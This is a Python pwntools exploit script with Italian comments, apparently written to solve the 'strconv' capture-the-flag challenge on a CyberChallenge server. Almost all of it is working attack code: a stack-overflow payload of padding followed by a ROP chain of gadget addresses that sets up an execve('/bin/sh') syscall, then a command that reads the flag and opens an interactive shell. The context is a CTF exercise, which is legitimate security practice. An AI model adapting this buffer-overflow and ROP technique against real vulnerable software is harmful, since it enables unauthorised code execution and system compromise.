#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template strconv
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'strconv')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("strconv.challs.cyberchallenge.it",37000)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# SHSTK:      Enabled
# IBT:        Enabled
# Stripped:   No
'''
strconv         0x4b7204 0x68732f6e69622f /* '/bin/sh' */
0x0000000000450e67 : pop rax ; ret
0x000000000040249f : pop rdi ; ret
0x000000000040a58e : pop rsi ; ret
0x000000000040a58e : pop rsi ; ret
0x000000000049d4ea : pop rax ; pop rdx ; pop rbx ; ret # Uso questo gadget che è meglio dato che devo azzerare rdx e non ho altri gadget migliori
'''
binsh = 0x4b7204
popRdi = 0x000000000040249f
syscall_gadget = 0x402254   # Preso da ROPgadget --binary strconv --ropchain  
popRsi = 0x000000000040a58e
popRaxRdxRbx = 0x000000000049d4ea

payload = flat(
    b"\x00" + b"A"*263,
    popRaxRdxRbx, 0x3b, 0, 0,   # Metto in rax 0x3b, in rdx 0x0 e in rbx 0x0
    popRdi, binsh,              # Metto in rdi binsh
    popRsi, 0,                  # Metto in rsi 0x0
    syscall_gadget              # Chiamo una syscall
)




io = start()

print(io.recvuntil(b"> ").decode())

io.sendline(b"1")



print(io.recvuntil(b"Input : ").decode())

io.sendline(payload)

io.sendline(b"0")

io.sendline(b"cat ./flag")

print(io.recvline().decode())



io.interactive()


